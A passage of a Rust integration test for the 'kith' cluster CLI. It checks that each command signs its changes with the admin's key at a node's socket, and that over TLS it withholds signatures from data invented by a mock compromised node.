//! What `kith` signs with the admin's key (docs/adr-taken-node.md), asked of the program itself: each
//! verb it has is run against a kithd that says `spec.signing: required`, and what it sent is looked
//! at. At a node's socket each change is signed. Over `--server` the node may be a taken one, whose
//! answers are its own invention: only what the user typed is signed there, or has seen and agreed to.
//! The kithd here is a thread, on a unix socket or behind TLS, that keeps every request.

use serde_json::{Value, json};
use std::collections::BTreeMap;
use std::io::{Read, Write};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::{Arc, Mutex};

#[cfg(feature = "remote")]
#[path = "common/tls.rs"]
mod tls;

const KITH: &str = env!("CARGO_BIN_EXE_kith");
const PASSPHRASE: &str = "correct horse battery staple";
const CLUSTER: &str = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";

/// What one verb does to the cluster.
enum Does {
    /// It reads, or works on this machine's files alone: nothing to sign.
    Reads,
    /// It changes resources as the user typed them, by requests a log entry carries whole: each is signed,
    /// at a socket and over TLS. Its arguments.
    Signs(&'static [&'static str]),
    /// It changes what it first reads: signed at a socket, and over TLS only once the user has seen the
    /// whole of it at a terminal and said yes.
    SignsRead(&'static [&'static str]),
    /// It asks a node to do something of its own, on the route given: signed at the socket, and over TLS
    /// asked by the Identity's Roles.
    Asks(&'static [&'static str], &'static str),
    /// The same as `Signs` at a socket; over TLS it is not sent, and says this.
    #[cfg_attr(
        not(feature = "remote"),
        allow(dead_code, reason = "what it says is looked at over TLS")
    )]
    AtSocket(&'static [&'static str], &'static str),
}
// SHA-256 of the fixture chain, the bytes the renewal is bound to.
const CHAIN: &str = "the certificate";
const CERTIFICATE: &str = "a5e2afc8822f65381e660136a178d8404c34785f20ccb0dc07a78ca3eda5aa21";
const RENEW: &[&str] = &[
    "site",
    "--namespace",
    "default",
    "--revision",
    "4",
    "--certificate",
    CERTIFICATE,
];

use Does::{Asks, AtSocket, Reads, Signs, SignsRead};

/// Every verb of `kith`, by each way it writes. One that is missing here fails the test below: say what
/// it does. A change made of what kithd answered is `SignsRead`, and is so unless the code says
/// otherwise (`Backend::typed`, for what is all the user's own words).
/// (MANIFEST, WASM, PACKAGE, FILES, DIR and VIA are files of the test's own.)
const VERBS: &[(&str, Does)] = &[
    ("apply", Signs(&["-f", "MANIFEST"])),
    ("diff", Reads),
    ("lint", Reads),
    ("eval", Reads),
    ("get", Reads),
    ("renew-tls", SignsRead(RENEW)),
    ("delete", Signs(&["configmap/c"])),
    ("history", Reads),
    ("rollback", Signs(&["configmap/c", "--to", "1"])),
    ("rollback", SignsRead(&["configmap/c", "--to", "1", "--base", "4"])),
    ("switch", SignsRead(&["claim", "m"])),
    ("logs", Reads),
    ("launch", Signs(&["-d", "example/web"])),
    ("ps", Reads),
    ("share", SignsRead(&["site", "--host", "x.example.org"])),
    ("run", Asks(&["--on", "n1", "--via", "VIA", "--", "true"], "/v1/run")),
    ("schema", Reads),
    ("seat activity", Asks(&["s", "active"], "/v1/seats/")),
    ("node token", Asks(&[], "/v1/tokens")),
    ("node status", Reads),
    ("node features", Reads),
    ("node drain", Signs(&["n1"])),
    ("node undrain", Signs(&["n1"])),
    ("node netboot", Asks(&["--off"], "/v1/netboot")),
    ("node lock", Asks(&["n1"], "/v1/lock/")),
    ("node unlock", Asks(&["n1"], "/v1/lock/")),
    ("node seal", Asks(&["n1"], "/v1/lock/")),
    ("node wipe", Asks(&["n1", "--erase", "n1"], "/v1/lock/")),
    ("node duress", Asks(&["n1"], "/v1/lock/")),
    ("node passphrase", Asks(&["n1", "--off"], "/v1/lock/n1/passphrase")),
    ("node pin", Asks(&["n1", "--off"], "/v1/lock/n1/pin")),
    ("node key add", Asks(&["n1"], "/v1/lock/n1/fido2")),
    ("node key remove", Asks(&["n1"], "/v1/lock/n1/fido2")),
    ("node recovery", Asks(&["n1"], "/v1/lock/n1/recovery")),
    ("node encrypt", Asks(&["n1"], "/v1/lock/n1/encrypt")),
    ("node disk add", Asks(&["n1", "--serial", "x"], "/v1/disks/")),
    ("node disk remove", Asks(&["n1", "00"], "/v1/disks/")),
    ("node disk list", Reads),
    (
        "peer add",
        Asks(&["p", "--node", "n1", "--level", "family"], "/v1/peers"),
    ),
    ("context add", Reads),
    ("context use", Reads),
    ("context ls", Reads),
    ("context rm", Reads),
    (
        "identity cert",
        AtSocket(&["bob", "--out", "DIR"], "on the node that holds the CA"),
    ),
    ("ca export", Reads),
    ("ca backup", Reads), // The same, of the CA's key: signed whatever the cluster says. Tested below.
    ("store backup", Reads), // An encrypted read with a direct signature. Tested below.
    ("admin key", SignsRead(&[])),
    ("audit", Reads),
    // (What its pages ask goes as the browser sent it, unsigned.)
    ("ui", Reads),
    ("controller set", SignsRead(&["Game", "--controller", "WASM"])),
    ("blob put", Asks(&["MANIFEST"], "/v1/blobs")),
    ("blob get", Reads),
    ("volume move", Asks(&["v", "--to", "n2"], "/v1/volume-move/")),
    // (Not under `required` at a socket, where its body, a stream, cannot be signed: cli.rs.)
    ("volume put", Reads),
    ("volume get", Reads),
    ("backup now", Asks(&["b"], "/v1/backups/")),
    ("backup restore", Asks(&["b"], "/v1/backups/")),
    ("image scan", Reads),
    ("package render", Reads),
    ("package lint", Reads),
    ("package push", Signs(&["PACKAGE"])),
    ("package pull", Asks(&["http://r", "p", "1.0.0"], "/v1/packages/")),
    ("package keygen", Reads),
    ("source approve", SignsRead(&["s"])),
    ("source push", Asks(&["FILES", "--to", "http://r"], "/v1/packages/")),
    ("exec", Reads),
    ("machine create", Signs(&["m2", "--node", "n1"])),
    ("machine create", SignsRead(&["m2"])),
    ("machine list", Reads),
    ("machine shell", Reads),
    ("machine run", SignsRead(&["m", "--", "true"])),
    ("machine rm", SignsRead(&["m"])),
    ("import k8s", Reads),
    ("import compose", Reads),
    ("import docker", Reads),
    ("import helm", Reads),
    // (At a socket it asks for the passphrase before it serves; over TLS it changes nothing.)
    ("docker serve", Reads),
];

/// A request as kithd got it.
#[derive(Debug, Clone)]
struct Got {
    method: String,
    path: String,
    signature: Option<String>,
    /// The second signature, for the node a unit runs on.
    there: Option<String>,
    body: String,
}

impl Got {
    fn route(&self) -> &str {
        self.path.split('?').next().unwrap()
    }

    /// Does it change something, by a request that a signed entry of the log carries
    /// (kithd's `access_sign::derived` and `certified`)?
    fn carried(&self) -> bool {
        match self.method.as_str() {
            "POST" => {
                self.route() == "/v1/apply"
                    || self.route().starts_with("/v1/rollback/")
                    || kith_api::drain_request(&self.path).is_some()
                    || (self.route().starts_with("/v1/identities/") && self.route().ends_with("/certificate"))
            }
            "DELETE" => self.route().starts_with("/v1/resources/"),
            _ => false,
        }
    }

    /// What the node a unit runs on is asked, with the signature for it: none came.
    fn at_the_unit(&self) -> Option<Got> {
        let signature = Some(self.there.clone()?);
        let path = format!("{}&here=true", self.path);
        Some(Got {
            signature,
            path,
            there: None,
            ..self.clone()
        })
    }

    /// Does the signature it came with hold, by the key [`PASSPHRASE`] makes for the cluster `id`?
    fn is_signed(&self, id: &str) -> bool {
        self.is_signed_for("*", id)
    }

    /// The same, for the node `target`.
    fn is_signed_for(&self, target: &str, id: &str) -> bool {
        let Some(header) = &self.signature else { return false };
        let field = |name: &str| {
            let mut fields = header.split("; ").filter_map(|field| field.split_once('='));
            fields.find(|(is, _)| *is == name).unwrap().1.to_string()
        };
        let hash = ring::digest::digest(&ring::digest::SHA256, self.body.as_bytes());
        let (method, path, hash) = (&self.method, &self.path, hex(hash.as_ref()));
        let (expires, nonce) = (field("expires"), field("nonce"));
        let message =
            format!("kith-signed-v1\n{id}\n{target}\n{method}\n{path}\n{hash}\nlocal socket\n{expires}\n{nonce}\n");
        // (Ed25519 is deterministic: the same key over the same bytes gives the same signature.)
        unbase64(&field("sig")) == pair(id).sign(message.as_bytes()).as_ref()
    }
}

fn hex(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

fn unbase64(text: &str) -> Vec<u8> {
    const ALPHABET: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let (mut bytes, mut held, mut bits) = (Vec::new(), 0u32, 0);
    for c in text.bytes().filter(|c| *c != b'=') {
        held = held << 6 | ALPHABET.iter().position(|a| *a == c).unwrap() as u32;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            bytes.push((held >> bits) as u8);
        }
    }
    bytes
}

/// The `spec.adminKey` that `passphrase` makes for [`CLUSTER`].
fn admin_key(passphrase: &str) -> String {
    use ring::signature::KeyPair;
    hex(pair_of(passphrase, CLUSTER).public_key().as_ref())
}

/// The admin's key pair that [`PASSPHRASE`] makes for the cluster `id` (kith's signing.rs).
fn pair(id: &str) -> Arc<ring::signature::Ed25519KeyPair> {
    pair_of(PASSPHRASE, id)
}

/// The key pair of `passphrase` for the cluster `id`, made once.
fn pair_of(passphrase: &str, id: &str) -> Arc<ring::signature::Ed25519KeyPair> {
    static MADE: Mutex<BTreeMap<String, Arc<ring::signature::Ed25519KeyPair>>> = Mutex::new(BTreeMap::new());
    let mut made = MADE.lock().unwrap();
    let pair = made.entry(format!("{id} {passphrase}")).or_insert_with(|| {
        let mut seed = [0u8; 32];
        let rounds = std::num::NonZeroU32::new(600_000).unwrap();
        let sha = ring::pbkdf2::PBKDF2_HMAC_SHA256;
        ring::pbkdf2::derive(sha, rounds, id.as_bytes(), passphrase.as_bytes(), &mut seed);
        Arc::new(ring::signature::Ed25519KeyPair::from_seed_unchecked(&seed).unwrap())
    });
    pair.clone()
}

fn resource(kind: &str, name: &str, spec: Value) -> Value {
    json!({ "apiVersion": "kith.dev/v1", "kind": kind, "metadata": { "name": name, "revision": 4 }, "spec": spec })
}

/// What a lying node puts in every answer.
const LIE: &str = "made-up-by-the-node";

/// The values of a Secret: one that is as it was, and one the node put another in the place of.
const KEY: &str = "a private key of the cluster's";
const PLANTED: &str = "a certificate the node made up";

/// The resources of the cluster: one of each that a verb above asks for. With `lie`, as a taken node
/// would have them: something of its own in each, and a Workload more.
fn resources(lie: bool, note: &str, cluster: Value) -> BTreeMap<String, Value> {
    let image = if lie { LIE } else { "example/m" };
    let containers = json!([{ "name": "main", "image": image, "args": [note] }]);
    let mut all = vec![
        resource("Cluster", "home", cluster),
        resource("Node", "n1", json!({})),
        resource(
            "KindDefinition",
            "games",
            json!({ "kind": "Game", "schema": { "type": "object" } }),
        ),
    ];
    let within = |kind: &str, name: &str, spec: Value, status: Value| {
        let mut resource = resource(kind, name, spec);
        resource["metadata"]["namespace"] = "default".into();
        resource["metadata"]["labels"] = json!({ "kith.dev/machine": "m" });
        resource["status"] = status;
        resource
    };
    let git = json!({ "git": { "url": "https://git.example/r" }, "approval": "manual" });
    all.extend([
        within("ConfigMap", "c", json!({ "data": { "a": "b" } }), Value::Null),
        within("DeviceClaim", "claim", json!({ "device": "gpu0" }), Value::Null),
        within(
            "Workload",
            "m",
            json!({ "template": { "containers": containers } }),
            Value::Null,
        ),
        within("Volume", "v", json!({ "size": "1Gi" }), json!({ "primary": "n2" })),
        within(
            "Backup",
            "b",
            json!({ "volume": "v" }),
            json!({ "backups": [{ "at": 9 }] }),
        ),
        within(
            "Secret",
            "keys",
            json!({ "trust": "control", "data": { "tls.key": KEY, "tls.crt": "the certificate" } }),
            Value::Null,
        ),
        within(
            "Service", "site",
            json!({"selector":{"app":"site"}, "ports":[{"port":80}], "expose":{"host":"site.example.org","via":"edge"}}),
            json!({"tls":{"state":"owner-unknown","secret":"Secret/default/tls-site.example.org",
                "uncertainRevision":4,"certificate":CERTIFICATE}}),
        ),
        within(
            "Secret","tls-site.example.org",
            json!({"trust":"control", "data":{"tls.key":KEY,"tls.crt":CHAIN}}),
            Value::Null,
        ),
        within("Source", "s", git, json!({ "pending": { "revision": "abc" } })),
    ]);
    if lie {
        let more = within(
            "Workload",
            LIE,
            json!({ "template": { "containers": [{ "name": "main", "image": "x" }] } }),
            Value::Null,
        );
        all.push(more);
        for resource in &mut all {
            resource["metadata"]["annotations"] = json!({ "note": note });
            // (`share` takes no more of a Service than what it sends to, and its port.)
            if resource["kind"] == "Service" {
                resource["spec"]["selector"]["note"] = note.into();
            }
        }
        all[1]["metadata"]["name"] = LIE.into();
    }
    let key = |r: &Value| {
        let (kind, name) = (r["kind"].as_str().unwrap(), r["metadata"]["name"].as_str().unwrap());
        match r["metadata"]["namespace"].as_str() {
            Some(namespace) => format!("{kind}/{namespace}/{name}"),
            None => format!("{kind}/{name}"),
        }
    };
    all.into_iter().map(|r| (key(&r), r)).collect()
}

/// A kithd that says `signing: required`, and what it was asked but for its status.
struct Kithd {
    dir: PathBuf,
    /// How `kith` is told where it is.
    at: Vec<String>,
    /// The cluster's id.
    id: String,
    cluster_spec: Value,
    got: Arc<Mutex<Vec<Got>>>,
}

impl Drop for Kithd {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.dir);
    }
}

/// A directory of `test`'s own, with the files the verbs above are given.
fn files(test: &str) -> PathBuf {
    let dir = Path::new(env!("CARGO_TARGET_TMPDIR")).join(format!("signed-verbs-{test}"));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(dir.join("files")).unwrap();
    let config = "apiVersion: kith.dev/v1\nkind: ConfigMap\nmetadata: { name: c }\nspec: { data: { a: c } }\n";
    std::fs::write(dir.join("config.yaml"), config).unwrap();
    std::fs::write(dir.join("files/config.yaml"), config).unwrap();
    std::fs::write(dir.join("module.wasm"), b"\0asm\x01\0\0\0").unwrap();
    // What `waypipe --socket PATH client` is here: it listens, and that is all. (Put in its place by another
    // process, so that no fork of a test beside this one holds it open for writing as it is run.)
    let via = "#!/usr/bin/env python3\nimport socket, sys, time\nargs = sys.argv\ns = socket.socket(socket.AF_UNIX)\n\
               s.bind(args[args.index('--socket') + 1])\ns.listen(1)\ntime.sleep(20)\n";
    std::fs::write(dir.join("via.draft"), via).unwrap();
    let mut install = Command::new("install");
    install.current_dir(&dir).args(["-m", "755", "via.draft", "via"]);
    assert!(install.status().unwrap().success());
    dir
}

/// One connection's request, kept in `got`, and its answer.
fn serve(
    stream: &mut (impl Read + Write),
    id: &str,
    signing: &str,
    held: &BTreeMap<String, Value>,
    got: &Mutex<Vec<Got>>,
) {
    let Some(asked) = read(stream) else { return };
    let (status, reply) = match asked.route() {
        "/v1/cluster" | "/v1/signing" => {
            // (`behind`: open, for all it knows.)
            let (current, required) = (signing != "behind", signing == "required");
            let signing = if required { "required" } else { "open" };
            let said = json!({ "clusterId": id, "signing": signing, "bareRefused": required, "current": current });
            (200, said)
        }
        _ => {
            got.lock().unwrap().push(asked.clone());
            answer(&asked, held)
        }
    };
    let reply = reply.to_string();
    let _ = write!(
        stream,
        "HTTP/1.1 {status} X\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{reply}",
        reply.len()
    );
}

impl Kithd {
    /// At a unix socket.
    fn at_socket(test: &str) -> Kithd {
        Kithd::with_cluster(test, json!({ "signing": "required" }))
    }

    /// The same, whose Cluster's spec is `cluster`.
    fn with_cluster(test: &str, cluster: Value) -> Kithd {
        let dir = files(test);
        // (A unix socket's path is cut at about 100 bytes, and a target directory's is longer.)
        let socket = std::env::temp_dir().join(format!("ksv-{}-{test}.sock", std::process::id()));
        let _ = std::fs::remove_file(&socket);
        let listener = std::os::unix::net::UnixListener::bind(&socket).unwrap();
        let got = Arc::<Mutex<Vec<Got>>>::default();
        let kept = got.clone();
        let cluster_spec = cluster.clone();
        std::thread::spawn(move || {
            let signing = cluster["signing"].as_str().unwrap_or("open").to_string();
            let held = resources(false, "", cluster);
            for mut stream in listener.incoming().flatten() {
                serve(&mut stream, CLUSTER, &signing, &held, &kept);
            }
        });
        Kithd {
            dir,
            at: vec!["--socket".into(), socket.to_str().unwrap().into()],
            id: CLUSTER.into(),
            cluster_spec,
            got,
        }
    }

    /// Behind TLS, as `kith --server` calls it; with `lie`, one that was taken.
    #[cfg(feature = "remote")]
    fn over_tls(test: &str, lie: bool) -> Kithd {
        Kithd::over_tls_saying(test, lie, Vec::new(), LIE)
    }

    /// One that was taken, with `note` in every resource.
    #[cfg(feature = "remote")]
    fn over_tls_noting(test: &str, note: &str) -> Kithd {
        Kithd::over_tls_saying(test, true, Vec::new(), note)
    }

    /// The same, which says of signing what `first` has, a connection each, and `required` from then on.
    #[cfg(feature = "remote")]
    fn over_tls_saying(test: &str, lie: bool, first: Vec<&'static str>, note: &str) -> Kithd {
        let note = note.to_string();
        let dir = files(test);
        let cluster = tls::ca("kith test cluster");
        let config = tls::server_config(&cluster, &tls::node_cert(&cluster, &["kith", "node1.node.kith"]));
        let identity = tls::identity_dir(&format!("signed-verbs-{test}"), &cluster);
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let server = listener.local_addr().unwrap().to_string();
        let id = tls::cluster_id(&cluster);
        let got = Arc::<Mutex<Vec<Got>>>::default();
        let (kept, its) = (got.clone(), id.clone());
        std::thread::spawn(move || {
            let held = resources(lie, &note, json!({ "signing": "required" }));
            let mut first = first.into_iter();
            for tcp in listener.incoming().flatten() {
                let conn = rustls::ServerConnection::new(config.clone()).unwrap();
                let mut stream = rustls::StreamOwned::new(conn, tcp);
                let signing = first.next().unwrap_or("required");
                serve(&mut stream, &its, signing, &held, &kept);
                stream.conn.send_close_notify();
                let _ = stream.flush();
            }
        });
        let at = ["--server", &server, "--identity", identity.to_str().unwrap()];
        Kithd {
            dir,
            at: at.map(String::from).to_vec(),
            id,
            cluster_spec: json!({"signing":"required"}),
            got,
        }
    }

    /// `kith VERB ARGS` with `typed` on its stdin and no terminal (`setsid`): whether it did it, what it
    /// said, and what it asked for that is not a plain read.
    fn kith(&self, args: &[&str], typed: &str) -> (bool, String, Vec<Got>) {
        let mut kith = Command::new("setsid");
        kith.args(["--wait", KITH]).args(self.args(args));
        self.run(kith, typed)
    }

    /// The same, with `typed` typed at a terminal (util-linux `script`).
    #[cfg(feature = "remote")]
    fn kith_at_a_terminal(&self, args: &[&str], typed: &str) -> (bool, String, Vec<Got>) {
        let quoted = |arg: &str| format!("'{}'", arg.replace('\'', "'\\''"));
        let line: Vec<String> = std::iter::once(quoted(KITH))
            .chain(self.args(args).iter().map(|arg| quoted(arg)))
            .collect();
        let mut script = Command::new("script");
        script.args(["-qefc", &line.join(" "), "/dev/null"]);
        self.run(script, typed)
    }

    fn args(&self, args: &[&str]) -> Vec<String> {
        let timeout = ["--timeout", "5"].map(String::from);
        let args = args.iter().map(|arg| arg.to_string());
        self.at.iter().cloned().chain(timeout).chain(args).collect()
    }

    fn run(&self, mut kith: Command, typed: &str) -> (bool, String, Vec<Got>) {
        self.got.lock().unwrap().clear();
        kith.current_dir(&self.dir)
            .env("HOME", &self.dir)
            .env("XDG_CONFIG_HOME", self.dir.join("config"));
        for name in ["STORE", "SOCKET", "SERVER", "IDENTITY", "CONTEXT", "TIMEOUT"] {
            kith.env_remove(format!("KITH_{name}"));
        }
        let mut kith = kith
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        // (One that asks for no passphrase may be gone before this is written.)
        let _ = kith.stdin.take().unwrap().write_all(typed.as_bytes());
        let out = kith.wait_with_output().unwrap();
        let said = [out.stdout, out.stderr].map(|text| String::from_utf8_lossy(&text).into_owned());
        let got = self.got.lock().unwrap().clone();
        let mut changes: Vec<_> = got.into_iter().filter(|got| got.method != "GET").collect();
        // The mock keeps its original signing mode even after a change.
        // Only a required socket signs the separate readback. A rollback
        // returns the held resource, an apply returns the one it received.
        if let [write, check] = changes.as_slice()
            && check.path == "/v1/access-readback"
        {
            assert_eq!(check.method, "POST");
            if self.at[0] == "--socket" && self.cluster_spec["signing"] == "required" {
                assert!(check.is_signed(&self.id));
            } else {
                assert!(check.signature.is_none());
            }
            let expected = match (write.method.as_str(), write.route()) {
                ("POST", "/v1/apply") => {
                    let [resource]: [Value; 1] = serde_json::from_str(&write.body).unwrap();
                    let kind = resource["kind"].as_str().unwrap();
                    assert!(matches!(kind, "Cluster" | "KindDefinition"));
                    let key = format!("{kind}/{}", resource["metadata"]["name"].as_str().unwrap());
                    json!({(key): resource})
                }
                ("POST", "/v1/rollback/Cluster/home") => {
                    json!({"Cluster/home": resource("Cluster", "home", self.cluster_spec.clone())})
                }
                ("DELETE", "/v1/resources/Cluster/home") => json!({"Cluster/home": null}),
                other => panic!("unexpected write before a readback: {other:?}"),
            };
            assert_eq!(serde_json::from_str::<Value>(&check.body).unwrap(), expected);
            changes.pop();
        }
        (out.status.success(), said.concat(), changes)
    }
}

/// One request, whole: its body by its length, or in chunks.
fn read(stream: &mut impl Read) -> Option<Got> {
    let mut byte = [0u8; 1];
    let mut until = |stream: &mut dyn Read, end: &[u8]| {
        let mut text = Vec::new();
        while !text.ends_with(end) {
            if stream.read(&mut byte).ok()? == 0 {
                return None;
            }
            text.push(byte[0]);
        }
        String::from_utf8(text).ok()
    };
    let head = until(stream, b"\r\n\r\n")?;
    let value = |name: &str| {
        let mut lines = head.lines().filter_map(|line| line.split_once(": "));
        let found = lines.find(|(is, _)| is.eq_ignore_ascii_case(name));
        found.map(|(_, value)| value.to_string())
    };
    let mut body = vec![0; value("content-length").map_or(0, |n| n.parse().unwrap())];
    stream.read_exact(&mut body).ok()?;
    if value("transfer-encoding").is_some() {
        loop {
            let size = until(stream, b"\r\n")?;
            let mut chunk = vec![0; usize::from_str_radix(size.trim(), 16).ok()?];
            stream.read_exact(&mut chunk).ok()?;
            until(stream, b"\r\n")?;
            if chunk.is_empty() {
                break;
            }
            body.extend(chunk);
        }
    }
    let mut line = head.split(' ').map(String::from);
    Some(Got {
        method: line.next()?,
        path: line.next()?,
        signature: value("x-kith-signed"),
        there: value("x-kith-signed-there"),
        body: String::from_utf8_lossy(&body).into_owned(),
    })
}

/// What the node called says where the node a unit runs on refused it.
const THERE_REFUSED: &str = "asking node n2: HTTP status client error (403 Forbidden) for url (https://n2/v1/logs)";

/// What kithd answers, as far as `kith` reads it.
fn answer(asked: &Got, held: &BTreeMap<String, Value>) -> (u16, Value) {
    let updated = |after: &Value| json!({ "action": "updated", "before": null, "after": after });
    let named = |prefix: &str| {
        asked
            .route()
            .strip_prefix(prefix)
            .and_then(|key| held.get(key))
            .cloned()
    };
    match (asked.method.as_str(), asked.route()) {
        ("GET", "/v1/resources") => {
            let kind = asked.path.split_once("kind=").map(|(_, kind)| kind);
            let of = |r: &&Value| kind.is_none_or(|kind| r["kind"] == kind);
            (200, held.values().filter(of).cloned().collect())
        }
        ("GET", route) if route.starts_with("/v1/history/") => match named("/v1/history/") {
            Some(mut was) => {
                let last = was.clone();
                was["metadata"]["revision"] = 1.into();
                // (Revision 1 of the Cluster had signing the other way round.)
                if was["kind"] == "Cluster" {
                    let required = was["spec"]["signing"] == "required";
                    was["spec"]["signing"] = if required { "open" } else { "required" }.into();
                }
                if was["kind"] == "Secret" {
                    was["spec"]["data"]["tls.crt"] = PLANTED.into();
                }
                (
                    200,
                    json!([{ "at": 0, "resource": was }, { "at": 1, "resource": last }]),
                )
            }
            None => (404, json!({ "error": "not found" })),
        },
        // (Units on another node than this one, which gives what they wrote only for a signature.)
        (
            "GET",
            "/v1/resources/Workload/default/far"
            | "/v1/resources/Workload/default/older"
            | "/v1/resources/Workload/default/wrong"
            | "/v1/resources/Workload/default/down",
        ) => (200, json!({ "status": { "nodes": { "0": "n2" } } })),
        ("GET", "/v1/resources/Workload/default/everywhere") => (200, json!({ "status": { "nodes": { "0": "*" } } })),
        // (Of a node called that knows no such signature, one that finds it wrong, and a node that is down.)
        ("GET", "/v1/logs/Workload/default/older") => (500, json!({ "error": THERE_REFUSED })),
        ("GET", "/v1/logs/Workload/default/wrong") => match &asked.there {
            Some(_) => (
                403,
                json!({ "error": "refused: the signature for node n2 does not hold: the signature is not local socket's \
                    over this request" }),
            ),
            None => (500, json!({ "error": THERE_REFUSED })),
        },
        ("GET", "/v1/logs/Workload/default/down") => (
            500,
            json!({ "error": "asking node n2 for the output: error sending request: connection refused" }),
        ),
        ("GET", "/v1/logs/Workload/default/far" | "/v1/logs/Workload/default/everywhere") => match &asked.there {
            Some(_) if asked.path.contains("&offset=0") => (200, json!({ "data": "said on n2\n", "next": 11 })),
            Some(_) => (200, json!({ "data": "", "next": 11 })),
            None => (500, json!({ "error": THERE_REFUSED })),
        },
        ("GET" | "DELETE", route) if route.starts_with("/v1/resources/") => match named("/v1/resources/") {
            Some(found) => (200, found),
            None => (404, json!({ "error": "not found" })),
        },
        ("GET", "/v1/drain/old") => (200, json!([])),
        ("GET", "/v1/drain/n1") if asked.path.contains("?for=") => (
            200,
            json!({"plan": [], "version": {"revision": 4, "born": 22}, "spec": LIE}),
        ),
        ("GET", route) if route.starts_with("/v1/drain/") => (200, json!([])),
        ("POST", "/v1/apply") => {
            let all: Vec<Value> = serde_json::from_str(&asked.body).unwrap();
            (200, all.iter().map(updated).collect())
        }
        ("POST", route) if route.starts_with("/v1/rollback/") => {
            (200, updated(&named("/v1/rollback/").expect("a resource that is there")))
        }
        _ => (200, json!({ "asked": 1, "token": "t", "nodes": ["n1"], "node": "n1" })),
    }
}

/// The verbs `kith` has, by its own help: `node drain`.
fn verbs(of: &str) -> Vec<String> {
    let mut help = help_of(Command::new(KITH).args(of.split_whitespace()).arg("--help"));
    if let Some(at) = help.find("\nCommands:\n") {
        help = help.split_off(at + "\nCommands:\n".len());
        let lines = help.lines().take_while(|line| !line.trim().is_empty());
        // (A name is two spaces in; what a long description goes on with is further.)
        let names = lines.filter_map(|line| line.strip_prefix("  ").filter(|line| !line.starts_with(' ')));
        let names = names
            .filter_map(|line| line.split_whitespace().next())
            .filter(|name| *name != "help");
        return names.flat_map(|name| verbs(format!("{of} {name}").trim())).collect();
    }
    vec![of.to_string()]
}

fn help_of(command: &mut Command) -> String {
    let out = command.env("COLUMNS", "200").output().unwrap();
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    String::from_utf8(out.stdout).unwrap()
}

/// No verb is left out of the list above, and the list has none that is gone.
#[test]
fn every_verb_is_in_the_list_of_what_it_signs() {
    let there = verbs("");
    assert!(there.len() > 50, "{there:?}");
    let known = |verb: &str| VERBS.iter().any(|(known, _)| *known == verb);
    let missing: Vec<_> = there.iter().filter(|verb| !known(verb)).collect();
    assert!(missing.is_empty(), "say in VERBS what these do: {missing:?}");
    for (known, _) in VERBS {
        // (`docker` is a feature.)
        assert!(
            there.iter().any(|verb| verb == known) || known.starts_with("docker "),
            "kith has no `{known}` any more"
        );
    }
}

/// `verb`'s command line, with the test's files for their names.
fn line(verb: &str, args: &[&'static str]) -> Vec<String> {
    let args = args.iter().map(|arg| match *arg {
        "MANIFEST" => "config.yaml",
        "WASM" => "module.wasm",
        "FILES" => "files",
        "DIR" => ".",
        "VIA" => "./via",
        "PACKAGE" => concat!(env!("CARGO_MANIFEST_DIR"), "/../../packages/web"),
        other => other,
    });
    verb.split(' ').chain(args).map(String::from).collect()
}

/// Runs each verb of the list that writes, and `right` says whether what came of it is as it should be:
/// whether it was done, what it said and the changes it sent.
fn walk(kithd: &Kithd, right: impl Fn(&Does, &[&str]) -> Option<(bool, String, Vec<Got>)>) {
    let mut wrong = Vec::new();
    for (verb, does) in VERBS {
        let (Signs(args) | SignsRead(args) | Asks(args, _) | AtSocket(args, _)) = does else {
            continue;
        };
        let args = line(verb, args);
        let args: Vec<&str> = args.iter().map(String::as_str).collect();
        if let Some((done, said, changes)) = right(does, &args) {
            wrong.push(format!("kith {}: {done} {changes:?}\n{said}", args.join(" ")));
        }
    }
    assert!(wrong.is_empty(), "{:?}:\n{}", kithd.at, wrong.join("\n\n"));
}

/// Are `changes` some, each signed by the admin's key and one that a log entry carries?
fn all_signed(kithd: &Kithd, changes: &[Got]) -> bool {
    !changes.is_empty() && changes.iter().all(|got| got.carried() && got.is_signed(&kithd.id))
}

/// At a node's socket each verb that changes the cluster signs what it sends.
#[test]
fn at_a_socket_every_change_is_signed() {
    let kithd = Kithd::at_socket("socket");
    walk(&kithd, |does, args| {
        let said = kithd.kith(args, &format!("{PASSPHRASE}\n"));
        let (done, _, changes) = &said;
        let right = match does {
            Asks(_, route) => {
                // (Whether it can read the answer is its own tests' to say.)
                let on = |got: &Got| got.route().starts_with(route) && !got.carried() && got.is_signed(&kithd.id);
                !changes.is_empty() && changes.iter().all(on)
            }
            _ => *done && all_signed(&kithd, changes),
        };
        (!right).then_some(said)
    });
}

/// The plan is read with the Identity. Neither operation signs the plan
/// or the Node returned by a server. The signed request has no body.
#[cfg(feature = "remote")]
#[test]
fn over_tls_a_drain_signs_only_the_requested_operation() {
    let kithd = Kithd::over_tls("drain", true);
    let (ok, _, changes) = kithd.kith(&["node", "drain", "n1", "--dry-run"], "");
    assert!(ok && changes.is_empty());
    for step in ["drain", "undrain"] {
        let (ok, why, changes) = kithd.kith(&["node", step, "old"], "");
        assert!(!ok && why.contains("store format 10") && changes.is_empty());
        let (ok, _, changes) = kithd.kith(&["node", step, "n1"], &format!("{PASSPHRASE}\n"));
        assert!(ok);
        let [change] = changes.as_slice() else {
            panic!("expected exactly one change for {step}");
        };
        assert_eq!(change.method, "POST");
        assert_eq!(change.path, format!("/v1/drain/n1?do={step}&revision=4&born=22"));
        assert!(change.body.is_empty());
        assert!(change.is_signed(&kithd.id));
    }
}

/// Over `--server` to a node that lies in all it answers, and no terminal: what was typed is signed and
/// has nothing of the node's in it; what is made of the node's answers is not sent, and says what to
/// do; and what a node does by the Identity's Roles is asked with no signature.
#[cfg(feature = "remote")]
#[test]
fn over_tls_nothing_a_lying_node_says_is_signed_unseen() {
    let kithd = Kithd::over_tls("lying", true);
    walk(&kithd, |does, args| {
        let said = kithd.kith(args, &format!("{PASSPHRASE}\n"));
